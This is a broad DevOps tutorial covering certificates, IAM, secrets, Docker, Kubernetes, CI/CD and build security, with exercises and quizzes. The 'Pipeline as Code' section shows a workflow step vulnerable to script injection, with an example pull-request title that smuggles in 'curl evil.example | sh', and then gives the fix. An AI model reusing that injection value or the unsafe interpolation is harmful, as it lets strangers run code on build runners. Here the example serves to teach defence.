Remember that the padlock means the *connection* is private. It does not mean that the site is honest.

## Reading what a site presents

```bash
host=example.com
openssl s_client -connect $host:443 -servername $host </dev/null 2>/dev/null \
  | openssl x509 -noout -subject -issuer -dates -ext subjectAltName
```

Look at four things: does the list of names contain the address you typed? Who issued it? Is today between the two dates? And is the chain complete? For the last, find `Verify return code: 0 (ok)` in the full output of `s_client`.

An **incomplete chain** is a classic. The site works in your browser, which can find the missing piece, but fails in a mobile app or in `curl`. The server must send its own certificate **and** the intermediate one. With Certbot, that is `fullchain.pem`, not `cert.pem`.

## Common messages, translated

```
certificate has expired          renewal failed; also check the computer's clock
hostname mismatch                the name is not on the list, e.g. www is missing
self-signed certificate          fine on your laptop, not in public
unable to get local issuer       the chain is incomplete
```

Never "solve" these by switching verification off with `curl -k` or a similar setting in code. The connection would be encrypted, but you would not know to whom.

## Try it

Examine three sites and make a table with the issuer, the end date and the names covered. Set up a small check that warns you 21 days before one of them expires. Then create a certificate for `localhost` with `mkcert`, use it in a local server and explain why your own browser trusts it and your friend's does not.

? What does a certificate link together?
+ A domain name and a public key
- A user and a password
- Two servers in one room
! A trusted authority signs this link.
? What is the best way to avoid an expired certificate?
+ Automatic renewal plus an alert
- A note in a diary
- Turning off HTTPS
! Automation can fail quietly, so the alert matters too.
? Does the padlock prove a site is honest?
+ No, only that the connection is encrypted
- Yes, always
- Yes, if it is green
! Scam sites can have certificates as well.

# Identity & Access Management
**IAM** controls **who** can do **what** to **which** resources.

* **User**: a person. Better, let people sign in through your company account (single sign-on).
* **Group**: a set of users with the same rights.
* **Role**: rights that a person or service takes on for a short time, with temporary keys.
* **Policy**: the rules, usually in JSON.

```json
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Action": ["s3:GetObject", "s3:PutObject"],
    "Resource": "arn:aws:s3:::evolve-receipts/*"
  }]
}
```

This lets someone read and write objects in one bucket, and nothing else. An explicit **Deny** always beats an Allow.

The main principle is **least privilege**: give only what is needed. `"Action": "*"` is convenient on Monday and a disaster on Friday.

Habits that prevent most incidents:

* Turn on **MFA** for everyone. Lock the **root** account away and do not use it for daily work.
* Give servers and functions **roles**, not saved keys.
* Never put keys in code. Bots find keys on GitHub within minutes.
* Remove leavers the same day, and review rights regularly.

## Narrowing a policy that is too wide

A report script needs to read files from one folder of a bucket. Somebody gave it `"s3:*"` on `"*"`. Step by step:

```json
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "ListOnlyTheReportsFolder",
      "Effect": "Allow",
      "Action": "s3:ListBucket",
      "Resource": "arn:aws:s3:::kora-data",
      "Condition": { "StringLike": { "s3:prefix": "reports/*" } }
    },
    {
      "Sid": "ReadReports",
      "Effect": "Allow",
      "Action": "s3:GetObject",
      "Resource": "arn:aws:s3:::kora-data/reports/*"
    }
  ]
}
```

Notice that listing applies to the **bucket**, while reading applies to the **objects** (`/*` at the end). Mixing these up is the most common reason for a puzzling "Access Denied".

If the script is taken over, the attacker can read reports. They cannot delete anything, open customer files or start machines. That difference is called the **blast radius**.

## Finding out what is really needed

Do not guess. Start narrow, run it, read the error (it names the missing action) and add only that. For something that already exists, look at the "last accessed" information in IAM: rights that have not been used for 90 days can usually go.

## Try it

Write a policy that lets a backup job **add** files to a folder but not read or delete them. Why might that be useful against ransomware? Test it with the IAM policy simulator or a real test user. Then list everyone, and every service, with administrator rights in an account you use. For each, write down when those rights were last needed.

? A server needs to read from storage. What should you give it?
+ A role with that single permission
- Your own password
- The root account's keys
! Roles use temporary keys that nobody has to store.
? One policy allows an action and another denies it. What happens?
+ It is denied
- It is allowed
- It is decided at random
! An explicit deny always wins.
? What is least privilege?
+ Giving only the access that is needed
- Giving everyone the same access
- Having no users
! It limits the harm if an account is stolen.

# Secrets Management
A **secret** is anything that gives access: a password, an API key, a certificate. Leaked keys are found by automated scanners within minutes and used to run up bills or steal data.

Better places for them, from simple to strong:

* Environment variables set by your host, never in Git
* A secrets manager such as AWS Secrets Manager, Google Secret Manager or HashiCorp Vault, which controls access and records each use
* **No stored secret at all**

The last is the goal. GitHub Actions, for example, can prove who it is to your cloud and get access for a few minutes:

```yaml
permissions:
  id-token: write
  contents: read
steps:
  - uses: aws-actions/configure-aws-credentials@v5
    with:
      role-to-assume: arn:aws:iam::123456789012:role/deploy
      aws-region: eu-west-1
```

There is no key to steal. This is called **OIDC federation**.

If a secret leaks, **replace it first**. Deleting the commit is not enough, because copies exist. Then check the logs for how it was used.

Turn on secret scanning in your repository, and give each service its own key so that you can change one without breaking the rest.

## Fetching a secret when the app starts

```python
import json, functools
import boto3

@functools.lru_cache
def database_login():
    client = boto3.client("secretsmanager", region_name="eu-west-1")
    reply = client.get_secret_value(SecretId="shop/prod/database")
    return json.loads(reply["SecretString"])

login = database_login()
connect(host=login["host"], user=login["username"], password=login["password"])
```

There is no password in the code, the image or the settings. The server's **role** gives it the right to read this one secret, and the reading is recorded. If the password is rotated while the app is running, the connection fails once: clear the cache, fetch it again and retry.

## A leak at 4 p.m.

Someone pushes an AWS key to a public repository.

1. **Deactivate the key** in the console. This takes a minute, and can be undone if something breaks.
2. Search CloudTrail for that key: which calls, from which addresses, since when?
3. Look for new users, keys and machines, in **every** region. Attackers like quiet regions.
4. Create a new key only if one is truly needed. Prefer a role.
5. Write down what happened, and turn on push protection.

Deleting the commit is not on the list. It can wait until everything else is done.

## Try it

Search one of your projects, including its history, with Gitleaks. Then draw the path of one secret: where it is created, stored and read, who can see it and how it is changed. Mark every place where it is written in plain text. Move one of them to a better place this week, and practise replacing it while the app is running.

? A key was pushed to a public repository. What comes first?
+ Replace the key
- Delete the commit and relax
- Rename the repository
! Assume it has already been copied.
? What does OIDC federation avoid?
+ Storing a long-lived cloud key in CI
- Using Git
- Writing tests
! Access is granted for minutes, on proof of identity.
? Why give each service its own key?
+ You can change or remove one without breaking others
- It looks tidy
- Keys are lonely
! It also limits what a thief can reach.

# Docker Basics
A **container** packs an app with everything it needs, so that it runs the same on your laptop and on a server. It shares the host's kernel, so it is lighter than a virtual machine and starts in moments.

An **image** is the template, and a **container** is a running copy of it. A **Dockerfile** describes how to build the image:

```dockerfile
FROM node:22-alpine
WORKDIR /app
COPY package*.json ./
RUN npm ci --omit=dev
COPY . .
USER node
EXPOSE 3000
CMD ["node", "server.js"]
```

```bash
docker build -t orders:1.0 .
docker run -d --name orders -p 8080:3000 orders:1.0
docker logs -f orders
docker exec -it orders sh        # look inside
docker stop orders && docker rm orders
```

`-p 8080:3000` means port 8080 on your computer leads to 3000 inside.

**Order matters.** Docker keeps each step as a layer and reuses it if nothing changed. Copying `package.json` before the rest means a code change does not install everything again.

Containers are **disposable**. Files written inside vanish with them, so use a **volume** for data: `-v pgdata:/var/lib/postgresql/data`.

For several containers together, use **Docker Compose**: one `compose.yml` and `docker compose up`.

## An app and its database together

```yaml
# compose.yml
services:
  app:
    build: .
    ports: ["8080:3000"]
    environment:
      DATABASE_URL: postgres://shop:dev@db:5432/shop
    depends_on:
      db: { condition: service_healthy }
  db:
    image: postgres:17
    environment:
      POSTGRES_USER: shop
      POSTGRES_PASSWORD: dev
      POSTGRES_DB: shop
    volumes: ["data:/var/lib/postgresql/data"]
    healthcheck:
      test: ["CMD-SHELL", "pg_isready -U shop"]
      interval: 3s
      retries: 10
volumes:
  data:
```

`docker compose up --build` starts both. The app finds the database under the name `db`, because Compose gives them a shared network. A new colleague is ready to work after one command.

`docker compose down` keeps the data. Adding `-v` deletes the volume as well, so be careful with it.

## When a container stops at once

```bash
docker ps -a                       # what was its exit code?
docker logs orders                 # what did it say?
docker run -it --entrypoint sh orders:1.0    # go in and look around
```

Code 1 usually means that the app failed: read the log. 127 means that the command was not found. 137 means that it was killed, often because of memory. If it runs but you cannot reach it, the app may be listening on `127.0.0.1` **inside** the container. It must listen on `0.0.0.0`.

## Try it

Write a Dockerfile and a Compose file for a small app with a database. Add a row, run `down` and `up`, and check that it is still there. Then change one line of code and build again: which steps were cached? Move `COPY . .` above the installation step, repeat it and compare the times.

? What is the difference between an image and a container?
+ An image is the template; a container is a running copy
- They are the same
- A container is always larger
! You can start many containers from one image.
? Why copy package.json before the rest of the code?
+ So installing is skipped when only code changes
- It is alphabetical
- Docker requires it
! Unchanged layers are reused.
? What does -p 8080:3000 do?
+ Links port 8080 on the host to 3000 in the container
- Opens 8,080 containers
- Limits memory
! The host's port comes first.

# Container Images & Registries
A **registry** stores images: Docker Hub, GitHub Container Registry (`ghcr.io`), Amazon ECR, Google Artifact Registry.

```bash
docker tag orders:1.0 ghcr.io/evolve/orders:1.0
docker push ghcr.io/evolve/orders:1.0
```

**Tags** are only labels and can move. `latest` is simply a default name, not a promise that it is newest. In production, use an exact version or the commit ID, so you know what is running and can go back. A **digest** (`@sha256:...`) never changes.

Keep images small: they start faster and have less to attack. A **multi-stage** build leaves the tools behind:

```dockerfile
FROM node:22 AS build
WORKDIR /app
COPY package*.json ./
RUN npm ci
COPY . .
RUN npm run build

FROM nginx:alpine
COPY --from=build /app/dist /usr/share/nginx/html
```

Only the finished files go into the second image.

For safety:

* Start from official or trusted images, and rebuild often to get fixes.
* **Scan**: `trivy image orders:1.0`.
* Do not run as root.
* Never copy secrets in. They stay in the layers even if a later step deletes them.
* Add a `.dockerignore` with `.git`, `node_modules` and `.env`.

## From 1.1 GB to something sensible

Look at what makes an image large before you try to fix it:

```bash
docker images orders
docker history orders:1.0          # the size of each layer
```

Typical reductions, in the order of effort:

1. Add a `.dockerignore`. Often `.git` and local `node_modules` were being copied in.
2. Use a slim or Alpine base.
3. Install only production packages in the last stage.
4. Remove package lists in the **same** `RUN` line that creates them. If you delete them in a later step, they still sit in the earlier layer.

```dockerfile
RUN apt-get update \
 && apt-get install -y --no-install-recommends curl \
 && rm -rf /var/lib/apt/lists/*
```

Alpine uses a different C library (musl), and some Python and Node packages with native code behave differently or build slowly there. If you meet strange errors, try a `slim` image instead.

## Knowing what is running

Put the commit into the tag and into the image:

```bash
sha=$(git rev-parse --short HEAD)
docker build -t ghcr.io/kora/orders:$sha \
  --label org.opencontainers.image.revision=$sha .
```

When something fails at night, `docker inspect` tells you exactly which code it is. With `latest`, you would be guessing.

## Try it

Take an image of yours and record its size and the number of serious findings from `trivy image`. Apply the four steps one at a time and note both numbers after each. Which step helped most? Then check that no secret is inside, with `docker history --no-trunc`, and start the image as a user who is not root.

? Why avoid the latest tag in production?
+ You cannot be sure which version is running
- It is slower
- It costs more
! Use an exact version or commit ID.
? What is the purpose of a multi-stage build?
+ Leaving build tools out of the final image
- Running two apps
- Building at night
! The result is smaller and safer.
? You delete a secret in a later step of a Dockerfile. Is it gone?
+ No, it is still in an earlier layer
- Yes, completely
- Yes, after a week
! Never copy secrets into an image.

# Kubernetes Fundamentals
**Kubernetes** (K8s) runs containers across many machines. You tell it what you want, "three copies of this app", and it keeps making that true: it restarts failures, moves work from broken machines and adds copies under load.

A **cluster** has two parts:

* The **control plane** makes decisions. It includes the **API server** (everything goes through it), **etcd** (the store of what should exist), the **scheduler** (chooses a machine) and **controllers** (close the gap between wanted and real).
* **Worker nodes** run your containers. Each has a **kubelet**, which carries out instructions.

You work through `kubectl`:

```bash
kubectl get nodes
kubectl apply -f app.yaml
kubectl get pods -o wide
kubectl describe pod orders-7d9f     # events are at the bottom
kubectl logs orders-7d9f --previous  # logs from before a crash
```

**Namespaces** divide a cluster, for example by team.

To learn, run **kind** or **minikube** on your laptop. In real use, take a managed service (EKS, GKE, AKS), which looks after the control plane.

Ask whether you need it at all. For one website or a small team, a PaaS or Cloud Run is far less work. Kubernetes pays off with many services and people to run them.

## Watching it repair itself

With `kind` and `kubectl` installed:

```bash
kind create cluster
kubectl create deployment web --image=nginx:alpine --replicas=3
kubectl get pods -w &                    # keep watching
kubectl delete pod -l app=web --wait=false | head -1
```

You delete the pods, and within seconds new ones appear with different names. Nobody restarted them. You asked for three, a controller saw none, and it acted. This loop of comparing **wanted** with **real** is the whole idea of Kubernetes, and everything else is detail.

## Reading a pod that will not start

```
Status              Usual cause                         Look at
ImagePullBackOff    wrong name or tag, no login         describe
CrashLoopBackOff    the app starts and then fails       logs --previous
Pending             no machine has enough room          describe, Events
Running, 0/1        the readiness probe is failing      describe, logs
OOMKilled           over its memory limit               describe, Last State
```

Always do the same three things: `get`, `describe`, `logs`. The events at the bottom of `describe` answer most questions in one sentence. `BackOff` only means that Kubernetes is waiting longer between attempts. It is a symptom, and not the cause.

## Try it

Create the cluster and produce four of the statuses above on purpose: use an image that does not exist, a command that ends with an error, a request for 100 CPUs and a memory limit of 10 MB. For each, write down which line showed you the cause. Then delete the cluster with `kind delete cluster`. Would you be comfortable meeting these at 2 a.m.?

? What does Kubernetes do when a container crashes?
+ Starts a replacement
- Sends a letter
- Shuts down the cluster
! It keeps reality equal to what you asked for.
? Which part chooses the machine for new work?
+ The scheduler
- etcd
- kubectl
! etcd stores the wanted state.
? A small team runs one website. What is usually sensible?
+ A simpler platform such as a PaaS
- A large Kubernetes cluster
- Three clouds at once
! Kubernetes brings a lot of upkeep.

# Pods, Services, Deployments
Three objects do most of the work.

* A **Pod** is the smallest unit: one container, or a few that belong together. Pods come and go, and their addresses change.
* A **Deployment** keeps a number of identical pods running and handles updates.
* A **Service** gives them one steady name and shares the traffic.

```yaml
apiVersion: apps/v1
kind: Deployment
metadata: { name: orders }
spec:
  replicas: 3
  selector: { matchLabels: { app: orders } }
  template:
    metadata: { labels: { app: orders } }
    spec:
      containers:
        - name: orders
          image: ghcr.io/evolve/orders:1.0
          ports: [{ containerPort: 3000 }]
          resources:
            requests: { cpu: 100m, memory: 128Mi }
            limits: { memory: 256Mi }
          readinessProbe:
            httpGet: { path: /healthz, port: 3000 }
---
apiVersion: v1
kind: Service
metadata: { name: orders }
spec:
  selector: { app: orders }
  ports: [{ port: 80, targetPort: 3000 }]
```

**Labels** connect them: the service sends traffic to pods with `app: orders`. If a service gets no traffic, compare the labels first.

Other pods now reach it at `http://orders`. For the outside world, add an **Ingress** or a Gateway.

**ConfigMaps** hold settings and **Secrets** hold passwords. Secrets are only encoded by default, not encrypted, so limit access.

## Following a request that gets lost

The page does not load. Work from the inside to the outside:

```bash
kubectl get pods -l app=orders                    # 1. are they ready?
kubectl exec deploy/orders -- wget -qO- localhost:3000/healthz   # 2. does the app answer?
kubectl get endpointslices -l kubernetes.io/service-name=orders  # 3. does the service know them?
kubectl run probe --rm -it --image=busybox --restart=Never -- \
  wget -qO- http://orders                         # 4. from another pod?
kubectl get ingress                               # 5. and from outside?
```

The first step that fails is where the problem lives. If step 3 shows no addresses, the labels do not match or no pod is ready. If it shows addresses but step 4 fails, compare `targetPort` with the port on which the app really listens.

## Giving settings to a pod

```yaml
apiVersion: v1
kind: ConfigMap
metadata: { name: orders-config }
data:
  LOG_LEVEL: info
  PAYMENT_TIMEOUT_SECONDS: "5"
```

In the container, add `envFrom: [{ configMapRef: { name: orders-config } }]`. Values must be text, so the number needs quotes. A running pod does **not** notice when a ConfigMap changes: run `kubectl rollout restart deployment/orders`.

## Try it

Deploy a small app with three copies, a service and a ConfigMap. Open it with `kubectl port-forward service/orders 8080:80`. Then break one thing at a time: a label, `targetPort` and the readiness path. Use the five steps to find each. Which step found the most faults? Write your own one-page checklist from what you learned.

? Why use a Service rather than a pod's address?
+ Pods are replaced and their addresses change
- Pods have no address
- Services are free
! The service's name stays the same.
? How does a Service find its pods?
+ By matching labels
- By age
- By alphabetical order
! A wrong label means no traffic.
? What does a Deployment do?
+ Keeps the wanted number of pods running and updates them
- Stores passwords
- Draws charts
! You rarely create pods directly.

# Scaling & Rolling Updates
**Scaling** by hand: `kubectl scale deployment orders --replicas=5`. Automatically, with a **HorizontalPodAutoscaler**:

```yaml
apiVersion: autoscaling/v2
kind: HorizontalPodAutoscaler
metadata: { name: orders }
spec:
  scaleTargetRef: { apiVersion: apps/v1, kind: Deployment, name: orders }
  minReplicas: 2
  maxReplicas: 10
  metrics:
    - type: Resource
      resource:
        name: cpu
        target: { type: Utilization, averageUtilization: 70 }
```

The percentage is of the CPU **requested**, so requests must be set. A **cluster autoscaler** adds machines when pods no longer fit.

**Rolling updates** happen when you change the image:

```bash
kubectl set image deployment/orders orders=ghcr.io/evolve/orders:1.1
kubectl rollout status deployment/orders
kubectl rollout undo deployment/orders
```

New pods start, and old ones stop as the new become ready. **Probes** make this safe:

* **Readiness**: may it receive traffic? If not, it is left out.
* **Liveness**: is it stuck? If so, it is restarted. Do not check the database here, or one database problem will restart every pod.
* **Startup**: gives slow apps time to begin.

Handle **SIGTERM** in your app: stop taking new requests, finish the current ones, then exit. Otherwise each update loses a few.

## An update that nobody notices

```yaml
spec:
  replicas: 3
  strategy:
    type: RollingUpdate
    rollingUpdate: { maxSurge: 1, maxUnavailable: 0 }
  template:
    spec:
      terminationGracePeriodSeconds: 30
      containers:
        - name: orders
          image: ghcr.io/kora/orders:1.1
          readinessProbe:
            httpGet: { path: /readyz, port: 3000 }
            periodSeconds: 5
          lifecycle:
            preStop: { exec: { command: ["sleep", "5"] } }
```

`maxUnavailable: 0` means that a new pod must be ready before an old one goes. The five seconds of `sleep` look strange but have a purpose: when a pod is stopped, it takes a moment until every part of the cluster stops sending it traffic. Without the pause, a few requests reach a pod that is already closing.

Test it while requests are running:

```bash
while true; do
  curl -s -o /dev/null -w "%{http_code}\n" --max-time 2 http://localhost:8080/
done | uniq -c
```

If you see only 200 during the update, you have done it correctly.

## Autoscaling that behaves

Set the minimum to 2, never 1. Load rises faster than machines start, so leave room, with a target of about 60 to 70 percent. And check that the **database** can take the connections from the maximum number of copies. Otherwise, scaling the app up brings the database down.

## Try it

Deploy version 1, start the loop above and update to version 2. Count the failures, first without a readiness probe and then with it. Release a broken image and see what happens to the visitors: are any affected? Undo it with `rollout undo`. Finally, write down how long it took from noticing to being back.

? What does a readiness probe decide?
+ Whether a pod receives traffic
- Whether the code is well written
- How much a pod costs
! Pods that are not ready are left out.
? How do you undo a bad update?
+ kubectl rollout undo
- kubectl delete nodes
- Rebuild the cluster
! It returns to the previous version.
? Why keep the database out of the liveness check?
+ A database problem would restart every pod
- Databases have no address
- It would be too quick
! Restarting the app does not repair the database.

# CI/CD Concepts
**Continuous integration (CI)** means that everyone merges small changes often, and each is built and tested automatically. **Continuous delivery (CD)** means the software is always ready to release at the press of a button. **Continuous deployment** goes further: every change that passes goes live by itself.

A typical pipeline:

* **Commit** starts it.
* **Build** the app once.
* **Test**: quick tests first.
* **Scan** for security problems.
* **Deploy to staging** and check.
* **Deploy to production**, then watch.

Rules that make it work:

* **Build once, deploy the same package everywhere.** Building again for production means releasing something you have not tested.
* **Keep it quick.** Under about ten minutes, or people will avoid it.
* **A broken main branch comes first.** Everyone stops until it is green.
* Keep settings outside the package, so only they differ between environments.

Why does it help? Small changes are easy to understand and easy to undo. Releasing fifty changes at once every three months is hard and frightening.

Measure progress with the **DORA** metrics: how often you deploy, how long a change takes to go live, how many changes fail, and how quickly you recover.

## One change, followed for 14 minutes

```
10:02  Halima merges "Show delivery price earlier"
10:03  lint, types and unit tests                      1 min 10 s
10:05  image built once: orders:3f9a1c2                2 min
10:07  integration tests with a real database          2 min
10:08  image scanned, no serious findings              30 s
10:10  the same image runs on staging, smoke test OK
10:12  5% of production, errors normal for 3 minutes
10:16  100%
```

At 10:40, support reports that prices for Jos are missing. The change is small, so Halima knows at once where to look. They go back to the previous image at 10:43 and fix it calmly after lunch. Compare that with a quarterly release of 60 changes, in which nobody knows which one is guilty.

## Improving a slow process

Measure first. Write down how long a change waits at each step: for a review, for tests, for approval, for the release evening. In many teams, the machines need 20 minutes and the people need four days. Then a faster test server will change nothing, while smaller pull requests and a daily review time will.

## Try it

Take a project, yours or your team's, and write the timeline of the last change that went live, including the waiting. Mark which steps are done by hand. Choose the one that is slowest or most often forgotten and describe how to automate it. What must be true before you would let changes go live without a person pressing a button?

? What is the difference between continuous delivery and continuous deployment?
+ Deployment goes live automatically; delivery waits for a person
- They are the same
- Delivery has no tests
! Both keep the software ready to release.
? Why build only once?
+ So production runs exactly what was tested
- To save disk space
- Building twice is illegal
! A second build might differ.
? Why are small releases safer?
+ They are easier to understand and undo
- They need no tests
- They use less electricity
! If something breaks, there are few suspects.

# Automated Testing
Tests in the pipeline decide whether a change may continue. Arrange them so that quick ones run first:

* **Lint and type checks**: seconds.
* **Unit tests**: small pieces, seconds to a minute or two.
* **Integration tests**: with a real database in a container, minutes.
* **End-to-end tests**: a few vital journeys.
* **Smoke tests**: after release, "is it alive?"

Add security checks: **dependency scanning** for known flaws, **secret scanning**, static analysis (**SAST**) and container image scanning.

```yaml
services:
  postgres:
    image: postgres:17
    env:
      POSTGRES_PASSWORD: test
    ports: ["5432:5432"]
    options: >-
      --health-cmd "pg_isready"
      --health-interval 5s
      --health-retries 10
```

This gives GitHub Actions a real database for the length of the job.

A **flaky** test sometimes passes and sometimes fails with no change. It teaches people to press "run again" and ignore real failures. Fix it or take it out until it is fixed, with a task and a date.

**Coverage** shows which lines ran, not whether they were checked. Do not chase 100 percent. Ask instead: if I broke this, would a test fail?

## A smoke test for after the release

Unit tests cannot tell you that the certificate has expired or that a setting is missing in production. A short script can:

```bash
#!/usr/bin/env bash
set -euo pipefail
base="${1:?Usage: smoke.sh https://shop.example}"

check() {
  local path="$1" want="$2" text="${3:-}" body code
  body="$(mktemp)"
  code="$(curl -sS --max-time 10 --retry 3 --retry-connrefused -o "$body" -w '%{http_code}' "$base$path")"
  if [[ "$code" != "$want" ]] || { [[ -n "$text" ]] && ! grep -q "$text" "$body"; }; then
    echo "FAIL $path: $code (wanted $want ${text:+with \"$text\"})"; exit 1
  fi
  echo "ok   $path"
}

check /healthz      200
check /products     200 "Rice"
check /account      401
```

The last line checks that something is **refused**. A release that accidentally opens the account page to everybody would pass every "does it load?" test.

## Handling a flaky test

Repeat it 50 times, alone and together with the others. If it fails only with others, they share data. If it fails at midnight or at the end of a month, it uses the real clock. If it fails on slow machines, it waits a fixed time: wait for the **event** instead. Give it an owner and one week, or remove it from the gate.

## Try it

Write a smoke test with four checks for a site you own, including one page that must be refused. Break something and see whether it notices. Then look at a project's tests and delete, in your mind, one line of the program at a time. Would a test fail? Find the most important line for which the answer is no, and write that test.

? Which tests should run first?
+ The quickest, such as linting and unit tests
- End-to-end tests
- Smoke tests
! You find out about simple problems in seconds.
? Why are flaky tests harmful?
+ People begin to ignore real failures
- They use colours
- They are too fast
! Trust in the pipeline is lost.
? What does code coverage tell you?
+ Which lines ran during the tests
- That there are no bugs
- How fast the code is
! A line can run without its result being checked.

# Popular CI/CD Tools
* **GitHub Actions**: built into GitHub, with thousands of ready actions. A sensible default if your code is there.
* **GitLab CI/CD**: part of GitLab, with one file, `.gitlab-ci.yml`. Strong when you want everything in one product.
* **Jenkins**: old, free and very flexible. You run and update it yourself, and its many plug-ins need care. Still common in large companies.
* **CircleCI**, **Buildkite**, **Azure DevOps**: solid alternatives.
* **Argo CD** and **Flux**: for Kubernetes, using **GitOps**.

In **GitOps**, a Git repository describes what should be running. A tool inside the cluster keeps comparing and corrects any difference. To release, you merge; to undo, you revert. The pipeline does not need the cluster's keys.

A **runner** is the machine that carries out the job. Hosted runners are ready-made and fresh each time. Your own can be quicker or reach private networks, but you must keep them safe. Never let public pull requests run on them.

How to choose: where is your code, who will look after it, and what does it cost at your scale? For most teams the best tool is the one already beside the code. Concepts matter more than brands.

## The same job in two tools

GitHub Actions:

```yaml
name: test
on: [push]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with: { node-version: 22 }
      - run: npm ci
      - run: npm test
```

GitLab CI:

```yaml
stages: [test]
test:
  stage: test
  image: node:22
  script:
    - npm ci
    - npm test
```

The words differ, but the parts are the same: an event, a machine, some steps and a result. If you keep the real work in scripts (`npm test`, `./scripts/deploy.sh`), moving from one tool to another takes a day and not a month. If you spread it over 40 lines of tool-specific settings, you are tied to that tool.

## Working out the cost

Suppose a team has 12 people, each pushes 6 times a day, and a run takes 9 minutes. That is 648 minutes a day, or about 13,600 in a month of 21 working days. Compare this with what is included in your plan. Then look for savings: cancel a run when a newer commit arrives, cache packages, and skip the long tests when only documentation has changed.

## Try it

Set up the same small pipeline in two tools and compare: time to the first green run, speed, how easy the log is to read and what is included free. Then calculate the monthly minutes for a team you know. Write a recommendation of five sentences, including what would make you change your mind a year from now.

? Which tool must you host and update yourself?
+ Jenkins
- GitHub Actions with hosted runners
- Gmail
! It offers flexibility in return for upkeep.
? How do you undo a release in GitOps?
+ Revert the change in Git
- Restart your laptop
- Edit the server by hand
! The cluster follows whatever Git says.
? What is a runner?
+ The machine that carries out pipeline jobs
- A fast employee
- A log file
! It can be hosted for you or your own.

# Pipeline as Code
**Pipeline as code** keeps the pipeline in a file beside the project, so it has history and review like everything else. In **GitHub Actions** it lives in `.github/workflows/`:

```yaml
name: CI
on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
          cache: npm
      - run: npm ci
      - run: npm run lint
      - run: npm test

  deploy:
    needs: test
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    environment: production
    steps:
      - uses: actions/checkout@v4
      - run: ./scripts/deploy.sh
        env:
          API_TOKEN: ${{ secrets.API_TOKEN }}
```

**Jobs** run at the same time unless `needs` says otherwise. **Steps** run in order.

Security matters, because a pipeline holds the keys to production:

* Give the smallest `permissions`.
* Keep secrets in the secret store, never in the file.
* Prefer **OIDC**, which gives short-lived cloud access with no stored key.
* Fix third-party actions to a full commit ID, as tags can be moved.

Keep the real work in scripts, so you can run them on your own machine.

## Making a pipeline quick and safe

```yaml
name: CI
on:
  pull_request:
concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: true
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    strategy:
      fail-fast: false
      matrix:
        node: [20, 22, 24]
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: ${{ matrix.node }}
          cache: npm
      - run: npm ci
      - run: npm test
```

`concurrency` stops the old run when you push again. `matrix` tests three versions side by side. `timeout-minutes` protects you from a test that never ends.

## A hole that is easy to miss

```yaml
- run: echo "Checking ${{ github.event.pull_request.title }}"      # dangerous
```

The title is written by whoever opens the pull request. If it is `"; curl evil.example | sh; "`, that text becomes part of your command. Pass it through a variable instead, where it stays plain text:

```yaml
- run: echo "Checking $TITLE"
  env:
    TITLE: ${{ github.event.pull_request.title }}
```

The tool `actionlint` finds this and many typing mistakes before you push.

## Try it

Add a matrix and a concurrency group to a pipeline, push twice quickly and watch the first run being cancelled. Run `actionlint` on your workflow files. Then read a pipeline as an attacker: which steps run code from a stranger's pull request, and which secrets can those steps see?

? What does needs: test do?
+ Runs the job only after test has succeeded
- Runs both at once
- Deletes the tests
! Without it, jobs run side by side.
? Where do secrets belong?
+ In the pipeline's secret store
- In the workflow file
- In a code comment
! Anything in the repository can be read by others.
? Why fix a third-party action to a commit ID?
+ A tag can be moved to different code
- It runs faster
- Tags are too long
! A commit ID always points at the same code.

# Deployment Strategies
How do you replace a running version without disturbing people?

* **Recreate**: stop the old, start the new. Simple, with downtime.
* **Rolling**: replace a few at a time. No downtime, but both versions run together for a while.
* **Blue-green**: keep two full environments. Prepare the new one, then switch all the traffic. You can go back at once, but need double the capacity for a time.
* **Canary**: send 5 percent of traffic to the new version, watch, then 25, 50, 100. Limits the harm, but needs good monitoring.
* **Feature flags**: release the code switched off and turn it on for chosen people later. This separates **deploying** from **releasing**.

The database is the hard part, since old and new code use it at the same time. Use **expand and contract**:

* Add the new column. Old code ignores it.
* Release code that writes both and reads the new one.
* Copy the old data across.
* Later, remove the old column.

Never rename a column in one step.

Before any release, know how you will **roll back** and how you will *notice* that you need to. A rollback you have never tried is only a hope.

## A canary with numbers

You send 5 percent of the traffic to the new version. After ten minutes:

```
              Requests   Errors   Error rate   p95
Old version   38,000     76       0.20%        310 ms
New version    2,000     22       1.10%        320 ms
```

More than five times as many errors: stop, and send everything back. About 22 people were affected. With a full release it would have been more than 400 in the same ten minutes.

Compare with the **old version at the same time**, not with yesterday. If a payment provider has problems, both columns go up, and the new version is innocent.

Decide the limits before you start: "Go back if the error rate is more than double, with at least 20 errors." In the middle of a release, everyone hopes that it will calm down.

## Choosing for your situation

* An internal tool with 30 users: **recreate**, at lunchtime. Tell them.
* An ordinary web app: **rolling**.
* A payment service with good monitoring: **canary**.
* A major change of server or database version: **blue-green**, because you can prepare and test the entire new environment.
* A new checkout that marketing wants to announce on Friday: deploy on Tuesday behind a **flag**, and switch it on when they are ready.

## Try it

Choose a strategy for three systems you know and explain each in two sentences. For one of them, write the release plan: steps, who watches what, the limits for going back and the exact command to do it. Try the way back in a test environment and time it. Would you still be able to go back an hour after the release, with new data in the database?

? Which strategy sends a small share of traffic to the new version first?
+ Canary
- Recreate
- Blue-green
! Few people are affected if it fails.
? What is the main advantage of blue-green?
+ You can switch back at once
- It needs half the servers
- It avoids testing
! The old environment is still there.
? Why not rename a database column in one step?
+ Old code still running would fail
- Databases forbid it
- It costs money
! Add the new one, move over, then remove the old.

# Securing the Build Pipeline
Your app is mostly other people's code: packages, base images, build tools. Attackers know this, and aim at the **supply chain** rather than at you.

What to do, roughly in order:

* **Lock versions.** Commit the lock file and install from it with `npm ci`
* **Wait a few days** before taking brand new releases, except urgent security fixes. Many bad packages are found quickly
* **Pin actions to a commit**, not a tag. A tag can be moved to different code
* **Scan** packages and images with a tool such as Trivy, and fix what is serious and reachable
* **Start from small images.** Less software, fewer holes

```yaml
